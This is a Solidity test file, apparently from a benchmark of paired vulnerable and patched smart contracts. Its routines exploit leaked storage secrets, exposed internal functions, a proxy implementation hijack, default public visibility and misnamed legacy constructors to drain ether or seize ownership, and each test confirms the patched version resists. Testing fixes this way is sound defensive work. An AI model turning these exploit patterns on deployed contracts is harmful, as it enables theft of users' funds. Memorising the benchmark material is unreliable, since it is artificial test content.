// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

import "./Helpers.sol";
import {Recoverable as V3101} from "../../src/pairs/B3_1/B31_01_vul.sol";
import {Recoverable as S3101} from "../../src/pairs/B3_1/B31_01_safe.sol";
import {GiftCards as V3102} from "../../src/pairs/B3_1/B31_02_vul.sol";
import {GiftCards as S3102} from "../../src/pairs/B3_1/B31_02_safe.sol";
import {GameToken as V3201} from "../../src/pairs/B3_2/B32_01_vul.sol";
import {GameToken as S3201} from "../../src/pairs/B3_2/B32_01_safe.sol";
import {Escrow as V3202} from "../../src/pairs/B3_2/B32_02_vul.sol";
import {Escrow as S3202} from "../../src/pairs/B3_2/B32_02_safe.sol";
import {Proxy as V3203} from "../../src/pairs/B3_2/B32_03_vul.sol";
import {Proxy as S3203} from "../../src/pairs/B3_2/B32_03_safe.sol";

interface ILegacy {
    function owner() external view returns (address);
    function withdraw() external;
    function setOwner(address) external;
    function changeOwner(address) external;
    function Walet() external payable;
    function ownable() external;
}

contract B3B44Test is ACTest {
    bytes32 constant CODE = keccak256("alice-secret");

    function _call(address t, bytes memory d) internal returns (bool ok) { (ok,) = t.call(d); }

    // B.3.1-01: the secret is read from storage slot 1
    function _a3101(address t) internal returns (bool) {
        bytes32 leaked = vm.load(t, bytes32(uint256(1)));
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("recover(bytes32)", leaked)) && _call(t, abi.encodeWithSignature("withdraw()"));
        vm.stopPrank();
        return ok && attacker.balance == 2 ether;
    }
    function test_B31_01_exploit_vul() public { vm.prank(alice); assertTrue(_a3101(address(new V3101{value: 2 ether}(CODE)))); }
    function test_B31_01_exploit_safe() public { vm.prank(alice); assertFalse(_a3101(address(new S3101{value: 2 ether}(keccak256(abi.encodePacked(CODE)))))); }
    function test_B31_01_legit_vul() public { vm.prank(alice); V3101 v = new V3101{value: 2 ether}(CODE); vm.prank(bob); v.recover(CODE); assertEq(v.owner(), bob); }
    function test_B31_01_legit_safe() public { vm.prank(alice); S3101 s = new S3101{value: 2 ether}(keccak256(abi.encodePacked(CODE))); vm.prank(bob); s.recover(CODE); assertEq(s.owner(), bob); }

    // B.3.1-02: the code is read from the mapping slot keccak(id, 1)
    function _a3102(address t) internal returns (bool) {
        bytes32 leaked = vm.load(t, keccak256(abi.encode(uint256(7), uint256(1))));
        vm.prank(attacker);
        return _call(t, abi.encodeWithSignature("redeem(uint256,bytes32)", uint256(7), leaked)) && attacker.balance == 1 ether;
    }
    function test_B31_02_exploit_vul() public { vm.prank(alice); V3102 v = new V3102(); vm.prank(alice); v.issue{value: 1 ether}(7, CODE); assertTrue(_a3102(address(v))); }
    function test_B31_02_exploit_safe() public { vm.prank(alice); S3102 s = new S3102(); vm.prank(alice); s.issue{value: 1 ether}(7, keccak256(abi.encodePacked(CODE))); assertFalse(_a3102(address(s))); }
    function test_B31_02_legit_vul() public { vm.prank(alice); V3102 v = new V3102(); vm.prank(alice); v.issue{value: 1 ether}(7, CODE); vm.prank(bob); v.redeem(7, CODE); assertEq(bob.balance, 1 ether); }
    function test_B31_02_legit_safe() public { vm.prank(alice); S3102 s = new S3102(); vm.prank(alice); s.issue{value: 1 ether}(7, keccak256(abi.encodePacked(CODE))); vm.prank(bob); s.redeem(7, CODE); assertEq(bob.balance, 1 ether); }

    // B.3.2-01 internal helper exposed
    function _a3201(address t) internal returns (bool) { vm.prank(attacker); return _call(t, abi.encodeWithSignature("_mint(address,uint256)", attacker, 1e24)) && V3201(t).balanceOf(attacker) == 1e24; }
    function test_B32_01_exploit_vul() public { vm.prank(alice); assertTrue(_a3201(address(new V3201()))); }
    function test_B32_01_exploit_safe() public { vm.prank(alice); assertFalse(_a3201(address(new S3201()))); }
    function test_B32_01_legit_vul() public { vm.prank(alice); V3201 v = new V3201(); vm.prank(alice); v.reward(bob, 5); assertEq(v.balanceOf(bob), 5); }
    function test_B32_01_legit_safe() public { vm.prank(alice); S3201 s = new S3201(); vm.prank(alice); s.reward(bob, 5); assertEq(s.balanceOf(bob), 5); }

    // B.3.2-02
    function _a3202(address t) internal returns (bool) {
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("_transferOwnership(address)", attacker)) && _call(t, abi.encodeWithSignature("release(address)", attacker));
        vm.stopPrank();
        return ok && attacker.balance == 2 ether;
    }
    function test_B32_02_exploit_vul() public { vm.prank(alice); assertTrue(_a3202(address(new V3202{value: 2 ether}()))); }
    function test_B32_02_exploit_safe() public { vm.prank(alice); assertFalse(_a3202(address(new S3202{value: 2 ether}()))); }
    function test_B32_02_legit_vul() public { vm.prank(alice); V3202 v = new V3202{value: 2 ether}(); vm.prank(alice); v.proposeOwner(bob); vm.prank(bob); v.acceptOwnership(); assertEq(v.owner(), bob); }
    function test_B32_02_legit_safe() public { vm.prank(alice); S3202 s = new S3202{value: 2 ether}(); vm.prank(alice); s.proposeOwner(bob); vm.prank(bob); s.acceptOwnership(); assertEq(s.owner(), bob); }

    // B.3.2-03
    function _a3203(address payable t) internal returns (bool) {
        Hijack h = new Hijack();
        vm.prank(attacker);
        if (!_call(t, abi.encodeWithSignature("_setImplementation(address)", address(h)))) return false;
        vm.prank(attacker);
        Hijack(t).drain(payable(attacker));
        return attacker.balance == 3 ether;
    }
    function _d3203(bool safe) internal returns (address payable t) {
        Hijack impl = new Hijack();
        vm.prank(alice);
        t = safe ? payable(address(new S3203(address(impl)))) : payable(address(new V3203(address(impl))));
        vm.deal(t, 3 ether);
    }
    function test_B32_03_exploit_vul() public { assertTrue(_a3203(_d3203(false))); }
    function test_B32_03_exploit_safe() public { assertFalse(_a3203(_d3203(true))); }
    function test_B32_03_legit_vul() public { address payable t = _d3203(false); vm.prank(alice); V3203(t).upgradeTo(address(9)); assertEq(V3203(t).implementation(), address(9)); }
    function test_B32_03_legit_safe() public { address payable t = _d3203(true); vm.prank(alice); S3203(t).upgradeTo(address(9)); assertEq(S3203(t).implementation(), address(9)); }

    // B.3.2-04 default public visibility (Solidity 0.4.24)
    function _d3204(string memory art) internal returns (address t) { vm.prank(alice); t = deployCode(art); vm.deal(t, 2 ether); }
    function _a3204(address t) internal returns (bool) {
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("setOwner(address)", attacker)) && _call(t, abi.encodeWithSignature("withdraw()"));
        vm.stopPrank();
        return ok && attacker.balance == 2 ether;
    }
    function test_B32_04_exploit_vul() public { assertTrue(_a3204(_d3204("B32_04_vul.sol:Bank"))); }
    function test_B32_04_exploit_safe() public { assertFalse(_a3204(_d3204("B32_04_safe.sol:Bank"))); }
    function test_B32_04_legit_vul() public { address t = _d3204("B32_04_vul.sol:Bank"); vm.prank(alice); ILegacy(t).changeOwner(bob); assertEq(ILegacy(t).owner(), bob); }
    function test_B32_04_legit_safe() public { address t = _d3204("B32_04_safe.sol:Bank"); vm.prank(alice); ILegacy(t).changeOwner(bob); assertEq(ILegacy(t).owner(), bob); }

    // B.4.4 constructor misnaming (Solidity 0.4.24): the intended constructor is an ordinary public function
    function _a44(address t, string memory fn) internal returns (bool) {
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature(fn)) && _call(t, abi.encodeWithSignature("withdraw()"));
        vm.stopPrank();
        return ok && attacker.balance == 2 ether;
    }
    function _l44(address t) internal { vm.prank(alice); ILegacy(t).withdraw(); assertEq(alice.balance, 100 ether + 2 ether); }
    function test_B44_01_exploit_vul() public { assertTrue(_a44(_d3204("B44_01_vul.sol:Wallet"), "Walet()")); }
    function test_B44_01_exploit_safe() public { assertFalse(_a44(_d3204("B44_01_safe.sol:Wallet"), "Walet()")); }
    function test_B44_01_legit_safe() public { _l44(_d3204("B44_01_safe.sol:Wallet")); }
    function test_B44_01_legit_vul() public { address t = _d3204("B44_01_vul.sol:Wallet"); vm.prank(alice); ILegacy(t).Walet(); _l44(t); }
    function test_B44_02_exploit_vul() public { assertTrue(_a44(_d3204("B44_02_vul.sol:Ownable"), "ownable()")); }
    function test_B44_02_exploit_safe() public { assertFalse(_a44(_d3204("B44_02_safe.sol:Ownable"), "ownable()")); }
    function test_B44_02_legit_safe() public { _l44(_d3204("B44_02_safe.sol:Ownable")); }
    function test_B44_02_legit_vul() public { address t = _d3204("B44_02_vul.sol:Ownable"); vm.prank(alice); ILegacy(t).ownable(); _l44(t); }
    function test_B44_03_exploit_vul() public { assertTrue(_a44(_d3204("B44_03_vul.sol:Fund"), "constructor()")); }
    function test_B44_03_exploit_safe() public { assertFalse(_a44(_d3204("B44_03_safe.sol:Fund"), "constructor()")); }
    function test_B44_03_legit_safe() public { _l44(_d3204("B44_03_safe.sol:Fund")); }
    function test_B44_03_legit_vul() public { address t = _d3204("B44_03_vul.sol:Fund"); vm.prank(alice); (bool ok,) = t.call(abi.encodeWithSignature("constructor()")); assertTrue(ok); _l44(t); }
}
